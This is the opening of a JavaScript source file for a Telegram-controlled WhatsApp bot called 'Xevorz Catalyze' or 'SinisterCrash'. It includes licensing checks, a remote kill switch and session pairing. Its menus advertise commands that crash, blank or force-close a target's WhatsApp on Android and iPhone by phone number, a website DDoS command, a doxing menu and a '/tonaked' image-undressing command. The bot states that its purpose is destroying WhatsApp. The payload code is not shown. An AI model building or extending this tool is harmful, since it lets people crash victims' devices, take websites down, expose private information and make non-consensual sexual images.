// -------------- Xzell. Xopz --------------- \\
// -------------- Base By : @xzellxopz -------------- \\ 
// -------------- Created : 14 December 2025
// ------------- Please Dont Share ---------- \\
// -------------- Please Dont Delete Credits ---------- \\
const {
    default: makeWASocket,
    useMultiFileAuthState,
    downloadContentFromMessage,
    emitGroupParticipantsUpdate,
    emitGroupUpdate,
    generateForwardMessage,
    generateWAMessageContent,
    generateWAMessage,
    makeInMemoryStore,
    prepareWAMessageMedia,
    generateWAMessageFromContent,
    MediaType,
    areJidsSameUser,
    WAMessageStatus,
    downloadAndSaveMediaMessage,
    AuthenticationState,
    GroupMetadata,
    initInMemoryKeyStore,
    getContentType,
    MiscMessageGenerationOptions,
    useSingleFileAuthState,
    BufferJSON,
    WAMessageProto,
    MessageOptions,
    WAFlag,
    WANode,
    WAMetric,
    ChatModification,
    MessageTypeProto,
    WALocationMessage,
    ReConnectMode,
    WAContextInfo,
    proto,
    WAGroupMetadata,
    ProxyAgent,
    waChatKey,
    MimetypeMap,
    MediaPathMap,
    WAContactMessage,
    WAContactsArrayMessage,
    WAGroupInviteMessage,
    WATextMessage,
    WAMessageContent,
    WAMessage,
    BaileysError,
    WA_MESSAGE_STATUS_TYPE,
    MediaConnInfo,
    URL_REGEX,
    WAUrlInfo,
    WA_DEFAULT_EPHEMERAL,
    WAMediaUpload,
    jidDecode,
    mentionedJid,
    processTime,
    Browser,
    MessageType,
    Presence,
    WA_MESSAGE_STUB_TYPES,
    Mimetype,
    relayWAMessage,
    Browsers,
    GroupSettingChange,
    DisConnectReason,
    WASocket,
    getStream,
    WAProto,
    isBaileys,
    AnyMessageContent,
    fetchLatestBaileysVersion,
    templateMessage,
    InteractiveMessage,
    Header,
} = require('@whiskeysockets/baileys');
const fs = require("fs-extra");
const P = require("pino");
const crypto = require("crypto");
const FormData = require("form-data");
const path = require("path");
const { GoogleGenAI } = require("@google/genai");
const sessions = new Map();
const { exec } = require("child_process")
const https = require("https")
const sharp = require("sharp");
const cd = "./Assèts/cooldown.json";
const vm = require('vm');
const axios = require("axios");
const chalk = require("chalk");
const moment = require('moment');
const config = require("./Sèttings/config.js");
const { v4, uuidv4 } = require("uuid")
const { pipeline } = require("stream")
const { promisify } = require("util")
const streamPipeline = promisify(pipeline)
const { OpenAI } = require("openai");
const TelegramBot = require("node-telegram-bot-api");
const BOT_TOKEN = config.BOT_TOKEN;
const OWNER_ID = config.OWNER_ID;
const SESSIONS_DIR = "./sessions";
const SESSIONS_FILE = "./sessions/active_sessions.json";
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const bot = new TelegramBot(BOT_TOKEN, { polling: true });
const blacklist = ["8461214077", "8434073344", "7480469593"]; // tambahin aja jngn hapus
    
function formatMemory() {
  const usedMB = process.memoryUsage().rss / 1024 / 1024;
  return `${usedMB.toFixed(0)} MB`;
}
// ~ Thumbnail
const imageThumbnail = "https://files.catbox.moe/lq68ml.jpg";

// ~ Database Url
const databaseURL = "https://raw.githubusercontent.com/mazfa2806/DatabaseV5/refs/heads/main/database.json";

let tokensRegistered = false;
async function isTokenRegistered(token) {
    try {
        const response = await axios.get(databaseURL);
        const tokenData = response.data;

        if (!tokenData.tokens.includes(token)) {
            console.log(chalk.red(`
      ⠀⠀⠀⢀⡠⠄⠒⠈⠉⠉⠁⠀⠉⠉⠁⠒⠠⠄⡀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⡠⠂⠁⠀⠀⢀⡀⠤⠄⠀⠀⠠⠤⢄⡀⠀⠀⠈⠑⢤⡀⠀⠀⠀⠀
⠀⠀⠀⡠⠊⠀⠀⢠⡔⠊⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠢⢄⠀⠀⠈⢦⠀⠀⠀
⠀⢀⠌⠀⠀⣀⠀⠀⠙⢆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠑⢄⠀⠀⠱⡀⠀
⠀⠎⠀⠀⡰⠁⠑⢄⠀⠀⠑⢄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢣⠀⠀⠐⡀
⠸⠀⠀⠰⠁⠀⠀⠀⠑⢄⠀⠀⠑⢄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢃⠀⠀⢡
⡇⠀⠀⠇⠀⠀⠀⠀⠀⠀⠑⢄⠀⠀⠑⢤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠀⠀⠘
⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠑⢄⠀⠀⠙⢄⠀⠀⠀⠀⠀⠀⠀⠀⠀⡆⠀⠀
⡇⠀⠀⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠑⢄⠀⠀⠑⢄⠀⠀⠀⠀⠀⠀⢀⠀⠀⢠
⢱⠀⠀⠱⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠑⢄⠀⠀⠑⢄⠀⠀⠀⠀⡜⠀⠀⡘
⠀⢆⠀⠀⠡⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠑⢄⠀⠀⠑⢦⡀⡜⠀⠀⢠⠁
⠀⠈⢧⡀⠀⠑⢄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠑⢄⠀⠀⠉⠀⠀⡰⠃⠀
⠀⠀⠀⠑⣄⠀⠀⠑⠢⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⠤⠃⠀⠀⢀⠜⠁⠀⠀
⠀⠀⠀⠀⠈⠓⢄⡀⠀⠀⠉⠐⠒⠀⠀⠀⠀⠐⠂⠉⠀⠀⠀⡠⠔⠁⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠈⠐⠢⠄⣀⣀⣀⠀⠀⢀⣀⣀⠠⠄⢂⠁⠀⠀⠀⠀⠀⠀⠀
¡ ᬊ Xevorz ༑ᐧ Catalyze ¡\n❌ ⵢ Your Bot Token Is Not Registered\n— Please Contact The Owner\n— @xzellxopz ( Telegram )`));
            process.exit(1); // Keluar dari script
            tokensRegistered = false;
        } else {
            console.log(chalk.magenta(`
      ⠀⠀⢀⣴⣿⣿⣿⣷⣶⣴⣾⣿⣿⣿⣦⡀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⣀⣤⣤⣴⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣤⣤⣤⡄⠀⠀⠀⠀
⠀⠀⠀⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣷⠀⠀⠀
⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡀⠄⠀
⢀⣤⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣾⣧⣦⡀
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⠁⠈⠻⣿⣿⣿⣿⣿⣿⣿
⢿⣿⣿⣿⣿⣿⣿⣿⡿⠻⣿⣿⣿⣿⣿⣿⣿⠟⠁⠀⢀⣴⣽⣾⢿⣿⣿⣿⣿⣿
⢈⣿⣿⣿⣿⣿⣿⣯⡀⠀⠈⠻⣿⣿⣿⠟⠀⠀⢀⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⡁
⣾⣿⣿⣿⣿⣿⣿⣿⣿⣦⡀⠀⠈⠛⠁⠀⢀⢐⣿⣿⣿⣾⢿⣿⣿⣿⣿⣿⣿⣷
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⡀⠀⢀⣴⣯⣿⣿⣿⣿⣿⣾⣽⣿⣿⣿⣿⣿⣿
⠈⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⠁
⠀⠀⠀⣿⣿⣿⣿⣿⣿⣷⣿⣿⣽⣿⣿⣿⣿⣿⣿⣿⢿⣿⣿⣿⣿⣿⣿⠇⠀⠀
⠀⠀⠀⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⣻⣿⣿⣿⣾⣿⣿⣿⣿⣿⡿⠀⠀⠀
⠀⠀⠀⠀⠉⠛⠛⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣯⣿⣿⠟⠛⠛⠉⠁⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠻⣿⣿⣿⠿⢿⡻⠿⣿⣿⣿⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀\n¡ ᬊ Xevorz ༑ᐧ Catalyze ¡\n– Version : 5.0\n– Developer : Xzell-Xopz\n– Telegram : @xzellxopz\n`));
        }
        tokensRegistered = true;
    } catch (error) {
        console.error("❌ ⵢ Gagal mengambil data token:", error.message);
        process.exit(1);
    }
}


isTokenRegistered(BOT_TOKEN);

const switchUrl = 'https://raw.githubusercontent.com/mazfa2806/security/refs/heads/main/switch.json';
async function checkSecurityAndStart() {
    try {
        // --- Cek Status Kill Switch --- \\
        const { data: switchData } = await axios.get(switchUrl, { timeout: 5000 });
        
        if (switchData.status === 'block') {
            const message = switchData.message || 'Lisensi telah dicabut.';
            
            console.error(chalk.red('[ ❌ ] ⵢ Akses Ditolak : Bot telah dihentikan!'));
            console.error(chalk.white(`From Devoloper : ${message}`));
            process.exit(1); 
        }

        return true; 

    } catch (e) {
        console.error(chalk.yellow('⚠️ ⵢ Gagal memverifikasi status dari GitHub. Menghentikan bot untuk keamanan.'), e.message);
        
        process.exit(1);
    }
}

function ensureFileExists(filePath, defaultData = []) {
    if (!fs.existsSync(filePath)) {
        fs.writeFileSync(filePath, JSON.stringify(defaultData, null, 2));
    }
}

ensureFileExists('./Dàtabase/premium.json');
ensureFileExists('./Dàtabase/admin.json');

let premiumUsers = JSON.parse(fs.readFileSync('./Dàtabase/premium.json'));
let adminUsers = JSON.parse(fs.readFileSync('./Dàtabase/admin.json'));

function savePremiumUsers() {
    fs.writeFileSync('./Dàtabase/premium.json', JSON.stringify(premiumUsers, null, 2));
}

function saveAdminUsers() {
    fs.writeFileSync('./Dàtabase/admin.json', JSON.stringify(adminUsers, null, 2));
}

function watchFile(filePath, updateCallback) {
    fs.watch(filePath, (eventType) => {
        if (eventType === 'change') {
            try {
                const updatedData = JSON.parse(fs.readFileSync(filePath));
                updateCallback(updatedData);
                console.log(`File ${filePath} updated successfully.`);
            } catch (error) {
                console.error(`Error updating ${filePath}:`, error.message);
            }
        }
    });
}

watchFile('./Dàtabase/premium.json', (data) => (premiumUsers = data));
watchFile('./Dàtabase/admin.json', (data) => (adminUsers = data));

const userIDS = './Dàtabase/userids.json';

function readUserIds() {
    try {
        const data = fs.readFileSync(userIDS, 'utf8');
        return JSON.parse(data);
    } catch (error) {
        console.error('Gagal membaca daftar ID pengguna:', error);
        return [];
    }
}


function saveUserIds(userIds) {
    try {
        fs.writeFileSync(userIDS, JSON.stringify(Array.from(userIds)), 'utf8');
    } catch (error) {
        console.error('Gagal menyimpan daftar ID pengguna:', error);
    }
}

const userIds = new Set(readUserIds());

function addUser(userId) {
    if (!userIds.has(userId)) {
        userIds.add(userId);
        saveUserIds(userIds);
        console.log(`User ${userId} Has Been Added.`);
    }
}

let sock;

function saveActiveSessions(botNumber) {
  try {
    const sessions = [];
    if (fs.existsSync(SESSIONS_FILE)) {
      const existing = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      if (!existing.includes(botNumber)) {
        sessions.push(...existing, botNumber);
      }
    } else {
      sessions.push(botNumber);
    }
    fs.writeFileSync(SESSIONS_FILE, JSON.stringify(sessions));
  } catch (error) {
    console.error("Error saving session:", error);
  }
}

async function initializeWhatsAppConnections() {
  try {
    if (fs.existsSync(SESSIONS_FILE)) {
      const activeNumbers = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      console.log(`Ditemukan ${activeNumbers.length} sesi WhatsApp aktif`);

      for (const botNumber of activeNumbers) {
        console.log(`Mencoba menghubungkan WhatsApp: ${botNumber}`);
        const sessionDir = createSessionDir(botNumber);
        const { state, saveCreds } = await useMultiFileAuthState(sessionDir);

        sock = makeWASocket ({
          auth: state,
          printQRInTerminal: true,
          logger: P({ level: "silent" }),
          defaultQueryTimeoutMs: undefined,
        });

        // Tunggu hingga koneksi terbentuk
        await new Promise((resolve, reject) => {
          sock.ev.on("Connection.update", async (update) => {
            const { Connection, lastDisConnect } = update;
            if (Connection === "open") {
              console.log(`Bot ${botNumber} terhubung!`);
              sessions.set(botNumber, sock);
              resolve();
            } else if (Connection === "close") {
              const shouldReConnect =
                lastDisConnect?.error?.output?.statusCode !==
                DisConnectReason.loggedOut;
              if (shouldReConnect) {
                console.log(`Mencoba menghubungkan ulang bot ${botNumber}...`);
                await initializeWhatsAppConnections();
              } else {
                reject(new Error("Koneksi ditutup"));
              }
            }
          });

          sock.ev.on("creds.update", saveCreds);
        });
      }
    }
  } catch (error) {
    console.error("Error initializing WhatsApp Connections:", error);
  }
}

let isWhatsAppConnected = false;
function createSessionDir(botNumber) {
  const deviceDir = path.join(SESSIONS_DIR, `device${botNumber}`);
  if (!fs.existsSync(deviceDir)) {
    fs.mkdirSync(deviceDir, { recursive: true });
  }
  return deviceDir;
}

async function ConnectToWhatsApp(botNumber, chatId) {
  let statusMessage

  async function sendStatus(caption) {
    if (statusMessage) {
      try {
        await bot.deleteMessage(chatId, statusMessage)
      } catch {}
    }
    statusMessage = await bot.sendPhoto(
      chatId,
      imageThumbnail,
      { caption, parse_mode: "HTML" }
    ).then(msg => msg.message_id)
  }

  await sendStatus(
    `
<blockquote><b>─ ¡ ᬊ Xevorz ༑ᐧ Catalyze ¡ ─</b></blockquote>
┃☰. Number : ${botNumber}
〢-╰➤ ° ↯ Status : Process
`
  )

  const sessionDir = createSessionDir(botNumber)
  const { state, saveCreds } = await useMultiFileAuthState(sessionDir)

  sock = makeWASocket({
    auth: state,
    printQRInTerminal: false,
    logger: P({ level: "silent" }),
    defaultQueryTimeoutMs: undefined
  })

  sock.ev.on("connection.update", async (update) => {
    const { connection, lastDisconnect } = update

    if (connection === "close") {
      isWhatsAppConnected = false
      const statusCode = lastDisconnect?.error?.output?.statusCode

      if (statusCode && statusCode >= 500 && statusCode < 600) {
        await sendStatus(
          `
<blockquote><b>─ ¡ ᬊ Xevorz ༑ᐧ Catalyze ¡ ─</b></blockquote>
┃☰. Number : ${botNumber}
〢-╰➤ ° ↯ Status : Not Connected
`
        )
        await ConnectToWhatsApp(botNumber, chatId)
      } else {
        await sendStatus(
          `
<blockquote><b>─ ¡ ᬊ Xevorz ༑ᐧ Catalyze ¡ ─</b></blockquote>
┃☰. Number : ${botNumber}
〢-╰➤ ° ↯ Status : Gagal ❌
`
        )
        try {
          fs.rmSync(sessionDir, { recursive: true, force: true })
        } catch {}
      }
    }

    if (connection === "open") {
      isWhatsAppConnected = true
      sessions.set(botNumber, sock)
      saveActiveSessions(botNumber)

      await sendStatus(
        `
<blockquote><b>─ ¡ ᬊ Xevorz ༑ᐧ Catalyze ¡ ─</b></blockquote>
┃☰. Number : ${botNumber}
〢-╰➤ ° ↯ Status : Connected 
`
      )
    }

    if (connection === "connecting") {
      await new Promise(r => setTimeout(r, 1000))
      try {
        if (!fs.existsSync(`${sessionDir}/creds.json`)) {
          let customcode = "XEVORZEL"
          const code = await sock.requestPairingCode(botNumber, customcode)
          const formattedCode = code.match(/.{1,4}/g)?.join("-") || code

          await sendStatus(
            `
<blockquote><b>─ ¡ ᬊ Xevorz ༑ᐧ Catalyze ¡ ─</b></blockquote>
┃☰. Number : ${botNumber}
〢-╰➤ ° ↯ Code Pairing :
<b>${formattedCode}</b>
`
          )
        }
      } catch (error) {
        isWhatsAppConnected = false
        await sendStatus(
          `
<blockquote><b>─ ¡ ᬊ Xevorz ༑ᐧ Catalyze ¡ ─</b></blockquote>
┃☰. Number : ${botNumber}
〢-╰➤ ° ↯ Error ❌ ${error.message}
`
        )
      }
    }
  })

  sock.ev.on("creds.update", saveCreds)
  return sock
}

// ~ Fungsional Function Before Parameters
function formatRuntime(seconds) {
  const days = Math.floor(seconds / (3600 * 24));
  const hours = Math.floor((seconds % (3600 * 24)) / 3600);
  const minutes = Math.floor((seconds % 3600) / 60);
  const secs = seconds % 60;
  
  return `${days} Days, ${hours} Hours, ${minutes} Minutes, ${secs} Seconds`;
}

const startTime = Math.floor(Date.now() / 1000); 

function getBotRuntime() {
  const now = Math.floor(Date.now() / 1000);
  return formatRuntime(now - startTime);
}

//~ Get Speed Bots
function getSpeed() {
  const startTime = process.hrtime();
  return getBotSpeed(startTime); 
}

//~ Date Now
function getCurrentDate() {
  const now = new Date();
  const options = { weekday: "long", year: "numeric", month: "long", day: "numeric" };
  return now.toLocaleDateString("id-ID", options); 
}

// ~ Cooldown
const loadCooldown = () => {
    try {
        const data = fs.readFileSync(cd)
        return JSON.parse(data).cooldown || 5
    } catch {
        return 5
    }
}

let cooldownData = fs.existsSync(cd) ? JSON.parse(fs.readFileSync(cd)) : { time: 5 * 60 * 1000, users: {} };

function saveCooldown() {
    fs.writeFileSync(cd, JSON.stringify(cooldownData, null, 2));
}

function checkCooldown(userId) {
    if (cooldownData.users[userId]) {
        const remainingTime = cooldownData.time - (Date.now() - cooldownData.users[userId]);
        if (remainingTime > 0) {
            return Math.ceil(remainingTime / 1000); 
        }
    }
    cooldownData.users[userId] = Date.now();
    saveCooldown();
    setTimeout(() => {
        delete cooldownData.users[userId];
        saveCooldown();
    }, cooldownData.time);
    return 0;
}

function setCooldown(timeString) {
    const match = timeString.match(/(\d+)([smh])/);
    if (!match) return "Format salah! Gunakan contoh: /setcd 5m";

    let [_, value, unit] = match;
    value = parseInt(value);

    if (unit === "s") cooldownData.time = value * 1000;
    else if (unit === "m") cooldownData.time = value * 60 * 1000;
    else if (unit === "h") cooldownData.time = value * 60 * 60 * 1000;

    saveCooldown();
    return ` Cooldown has been set to ${value}${unit}`;
}

function getPremiumStatus(userId) {
  const user = premiumUsers.find(user => user.id === userId);
  if (user && new Date(user.expiresAt) > new Date()) {
    return `Premium ! - ${new Date(user.expiresAt).toLocaleString("id-ID")}`;
  } else {
    return "Tidak - Tidak ada waktu aktif";
  }
}
 
function isOwner(userId) {
  return config.OWNER_ID.includes(userId.toString());
}

let users = [];
if (fs.existsSync("users.json")) {
  try {
    users = JSON.parse(fs.readFileSync("users.json"));
  } catch (err) {
    console.error("Gagal membaca users.json:", err);
    users = [];
  }
} else {
  fs.writeFileSync("users.json", JSON.stringify([]));
}

const bugRequests = {};
bot.on("message", async (msg) => {
  const chatId = msg.chat.id;
  if (!users.includes(chatId)) {
    users.push(chatId);
    fs.writeFileSync("users.json", JSON.stringify(users, null, 2));
  }
});

bot.onText(/^\/start(?:\s+(.+))?/, async (msg, match) => {
  const isAllowed = await checkSecurityAndStart();
  
   if (isAllowed) {
    }
   if (!tokensRegistered) {
    return bot.sendMessage(msg.chat.id, "❌ ⵢ Token Anda Tidak Terdaftar !!");
    process.exit(1);
  }
   if (blacklist.includes(msg.chat.id)) {
        return bot.sendMessage(msg.chat.id, "❌ ⵢ Anda Telah Masuk Dalam List Blacklist.");
    }
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const username = msg.from.username ? `@${msg.from.username}` : "Tidak ada username";
  const premiumStatus = getPremiumStatus(senderId);
  const runtime = getBotRuntime();
  const memory = formatMemory();
  const senderStatus = isWhatsAppConnected ? "Connected" : "Disconnect";
  const cooldown = checkCooldown(senderId);

  bot.sendPhoto(chatId, imageThumbnail, {
caption: `
┃☰ Olá  ${username} 
SinisterCrash Kembali Dengan Fitur Bug Terbaru 🚀
─ 私は WhatsApp を破壊することを目的とした , スクリプトボットです。よく使用してください。

┃☰  𝐁𝐨𝐭 𖣂 𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐭𝐢𝐨𝐧 ••✦
- Script Name : SinisterCrash
- Version :  7.0.0 Vip
- Author : MasfaOffc - @MazfaOffc
- Prefix : / - [ Slash ]

┃☰ 𝐒𝐭𝐚𝐭𝐮𝐬 𖣂 𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐭𝐢𝐨𝐧 ••✦
- Statueˋs Akses : ${premiumStatus}
- Sender Statueˋs : ${senderStatus}
- Memory Panel : ${memory}
- Cooldown Script : ${cooldown} Seconds

<b>© ⚊ MazfaOffc</b>
`,

    parse_mode: "HTML",
    reply_markup: {
     inline_keyboard: [
     [
      { text: "Trash ─( 🦠 )", callback_data: "trashmenu" },  
    ],
    [
      { text: "Acces ─( ⚙️ )", callback_data: "accesmenu" },
      { text: "Tools ─( 🛠 )", callback_data: "toolsmenu" }
    ],
    [ 
      { text: "Support ─( 🫀 )", callback_data: "thanksto" }
    ],
    [
      { text: "Informasi", url: "https://t.me/MazfaOffc" }
    ]
  ]
 }
 });
    const audioPath = path.join(__dirname, "./Assèts/Xevorz. Catalyze.mp3");
  await bot.sendAudio(chatId, audioPath, {
    caption: `SinisterCrash V7`,
    perfomer: `X`,
  });
});


bot.on("callback_query", async (query) => {
  try {
    const chatId = query.message.chat.id;
    const messageId = query.message.message_id;
    const username = query.from.username ? `@${query.from.username}` : "Tidak ada username";
    const senderId = query.from.id;
    const runtime = getBotRuntime();
    const memory = formatMemory();
    const senderStatus = isWhatsAppConnected ? "Connected" : "Disconnect";
    const cooldown = checkCooldown(senderId);
    const premiumStatus = getPremiumStatus(query.from.id);

    let caption = "";
    let replyMarkup = {};

    if (query.data === "trashmenu") {
      caption = `
<blockquote><b>¡ ᬊ Xevorz ༑ᐧ Catalyze ¡</b></blockquote>
( 🍁 ) Olá ${username} ¿
─ 私は WhatsApp を破壊することを目的とした <b>XevorZ - Catalyze </b>スクリプトボットです。よく使用してください。

✦••┈┈ ( 🍂 ) - 𝐁𝐨𝐭 𖣂 𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐭𝐢𝐨𝐧 ¡ ┈┈••✦
<b>𖥊. - Script Name : XevorZ - Catalyze</b>
<b>𖥊. - Version :  Seven - Collector</b>
<b>𖥊. - Author : Xzèll. Xòpz - @xzellxopz</b>
<b>𖥊. - Prefix : / - [ Slash ]</b>

<blockquote><b>─ #- Xevorz° ─( 🦠 )</b></blockquote>
<b>┃☰. - /Goblin « Number »
〢-╰➤ ° ↯ Delay Visible ¡
┃☰. - /Phoenix « Number »
〢-╰➤ ° ↯ Blank Android ¡
┃☰. - /Iosvalince « Number »
〢-╰➤ ° ↯ Crash IPhone ¡
┃☰. - /Forcenix « Number »
〢-╰➤ ° ↯ Forclose New ¡</b>

<b>© ⚊ Xzèll. Xòpz - ¿?</b>
`;
      replyMarkup = { inline_keyboard: [[{ text: "𖣂 ¡ #- Xevorz° ─( ↩️ )", callback_data: "back_to_main" }]] };
    }
    
    if (query.data === "accesmenu") {
      caption = `
<blockquote><b>¡ ᬊ Xevorz ༑ᐧ Catalyze ¡</b></blockquote>
( 🍁 ) Olá ${username} ¿
─ 私は WhatsApp を破壊することを目的とした <b>XevorZ - Catalyze </b>スクリプトボットです。よく使用してください。

✦••┈┈ ( 🍂 ) - 𝐁𝐨𝐭 𖣂 𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐭𝐢𝐨𝐧 ¡ ┈┈••✦
<b>𖥊. - Script Name : XevorZ - Catalyze</b>
<b>𖥊. - Version :  Seven - Collector</b>
<b>𖥊. - Author : Xzèll. Xòpz - @xzellxopz</b>
<b>𖥊. - Prefix : / - [ Slash ]</b>

<blockquote><b>─ #- Xevorz° ─( ⚙️ )</b></blockquote>
<b>┃☰. - /setcd « Duration »
〢-╰➤ ° ↯ Control Coldown Bugs ¡
┃☰. - /addadmin « ID » 
〢-╰➤ ° ↯ Add Admin Users ¡
┃☰. - /addprem « ID »
〢-╰➤ ° ↯ Add Premium Users 
┃☰. - /deladmin « ID »
〢-╰➤ ° ↯ Delete Admin Users ¡
┃☰. - /delprem « ID »
〢-╰➤ ° ↯ Delete Premium Users ¡
┃☰. - /connect « Number »
〢-╰➤ ° ↯ Connect To Whatsapp ¡</b>

<b>© ⚊ Xzèll. Xòpz - ¿?</b>
`;
      replyMarkup = { inline_keyboard: [[{ text: "𖣂 ¡ #- Xevorz° ─( ↩️ )", callback_data: "back_to_main" }]] };
    }

    if (query.data === "toolsmenu") {
      caption = `
<blockquote><b>¡ ᬊ Xevorz ༑ᐧ Catalyze ¡</b></blockquote>
( 🍁 ) Olá ${username} ¿
─ 私は WhatsApp を破壊することを目的とした <b>XevorZ - Catalyze </b>スクリプトボットです。よく使用してください。

✦••┈┈ ( 🍂 ) - 𝐁𝐨𝐭 𖣂 𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐭𝐢𝐨𝐧 ¡ ┈┈••✦
<b>𖥊. - Script Name : XevorZ - Catalyze</b>
<b>𖥊. - Version :  Seven - Collector</b>
<b>𖥊. - Author : Xzèll. Xòpz - @xzellxopz</b>
<b>𖥊. - Prefix : / - [ Slash ]</b>

<blockquote><b>─ #- Xevorz° ─( 🛠 )</b></blockquote>
<b>┃☰. - /ddoswebsite « Url »
〢-╰➤ ° ↯ Attack Website ¡
┃☰. - /fixcode « Reply Code »
〢-╰➤ ° ↯ Fixing Code Error ¡
┃☰. - /play « Song Name »
〢-╰➤ ° ↯ Search Music ¡
┃☰. - /ssiphone « Query »
〢-╰➤ ° ↯ Screenshot WhatsApp Ip ¡
┃☰. - /addfiture « Reply Code »
〢-╰➤ ° ↯ Add New Fitures ¡
┃☰. - /removebg « Reply Image »
〢-╰➤ ° ↯ Delete Baground Image ¡
┃☰. - /watermark « Reply Image »
〢-╰➤ ° ↯ Adding Watermark to Photos ¡
┃☰. - /tiktokdl « Url »
〢-╰➤ ° ↯ Download Media Tiktok ¡
┃☰. - /instagramdl « Url »
〢-╰➤ ° ↯ Download Media Instagram ¡
┃☰. - /pinterest « Query »
〢-╰➤ ° ↯ Search Image From Pinterest ¡</b>

<b>© ⚊ Xzèll. Xòpz - ¿?</b>
`;
      replyMarkup = { inline_keyboard: [
      [{ text: "𖣂 ¡ #- Xevorz° ─( 👥 )", callback_data: "grupmenu" }],
      [{ text: "𖣂 ¡ #- Xevorz° ─( 🔍 )", callback_data: "doxingmenu" }],
      [{ text: "𖣂 ¡ #- Xevorz° ─( 🛠️ - ➡️ )", callback_data: "tools_v2" }],
      [{ text: "𖣂 ¡ #- Xevorz° ─( ↩️ )", callback_data: "back_to_main" }]] };
    }
    
        if (query.data === "tools_v2") {
      caption = `
<blockquote><b>¡ ᬊ Xevorz ༑ᐧ Catalyze ¡</b></blockquote>
( 🍁 ) Olá ${username} ¿
─ 私は WhatsApp を破壊することを目的とした <b>XevorZ - Catalyze </b>スクリプトボットです。よく使用してください。

✦••┈┈ ( 🍂 ) - 𝐁𝐨𝐭 𖣂 𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐭𝐢𝐨𝐧 ¡ ┈┈••✦
<b>𖥊. - Script Name : XevorZ - Catalyze</b>
<b>𖥊. - Version :  Seven - Collector</b>
<b>𖥊. - Author : Xzèll. Xòpz - @xzellxopz</b>
<b>𖥊. - Prefix : / - [ Slash ]</b>

<blockquote><b>─ #- Xevorz° ─( 🛠 )</b></blockquote>
<b>┃☰. - /restart
〢-╰➤ ° ↯ Restart Bot Telegram ¡
┃☰. - /update « Reply File »
〢-╰➤ ° ↯ Replacing The index.js File ¡
┃☰. - /chatowner « Text »
〢-╰➤ ° ↯ Message Owner From Bot ¡
┃☰. - /sticker « Reply Image »
〢-╰➤ ° ↯ Convert Image To Sticker ¡
┃☰. - /getcode « Url »
〢-╰➤ ° ↯ Fetch HTML Code ¡
┃☰. - /enchtml - Reply File
〢-╰➤ ° ↯ Locking HTML Code ¡
┃☰. - /tourl « Reply Image »
〢-╰➤ ° ↯ Upload Image To Link ¡
┃☰. - /brat « Text »
〢-╰➤ ° ↯ Sticker Brat ¡
┃☰. - /tonaked « Reply Image »
〢-╰➤ ° ↯ To Naked Girls ¡</b>

<b>© ⚊ Xzèll. Xòpz - ¿?</b>
`;
      replyMarkup = { inline_keyboard: [
      [{ text: "𖣂 ¡ #- Xevorz° ─( 🛠️ - ⬅️ )", callback_data: "toolsmenu" }],
      [{ text: "𖣂 ¡ #- Xevorz° ─( ↩️ )", callback_data: "back_to_main" }]] };
    }
    
    
        if (query.data === "grupmenu") {
      caption = `
<blockquote><b>¡ ᬊ Xevorz ༑ᐧ Catalyze ¡</b></blockquote>
( 🍁 ) Olá ${username} ¿
─ 私は WhatsApp を破壊することを目的とした <b>XevorZ - Catalyze </b>スクリプトボットです。よく使用してください。

✦••┈┈ ( 🍂 ) - 𝐁𝐨𝐭 𖣂 𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐭𝐢𝐨𝐧 ¡ ┈┈••✦
<b>𖥊. - Script Name : XevorZ - Catalyze</b>
<b>𖥊. - Version :  Seven - Collector</b>
<b>𖥊. - Author : Xzèll. Xòpz - @xzellxopz</b>
<b>𖥊. - Prefix : / - [ Slash ]</b>

<blockquote><b>─ #- Xevorz° ─( 👥 )</b></blockquote>
<b>┃☰. - /promote « Reply Users »
〢-╰➤ ° ↯ Promote Users In Groups ¡
┃☰. - /demote « Reply Users »
〢-╰➤ ° ↯ Demote Users In Groups ¡
┃☰. - /setwelcome « Text / Photo »
〢-╰➤ ° ↯ Custom Text Welcome ¡
┃☰. - /welcome « on|off »
〢-╰➤ ° ↯ Settings On / Offline Welcome ¡
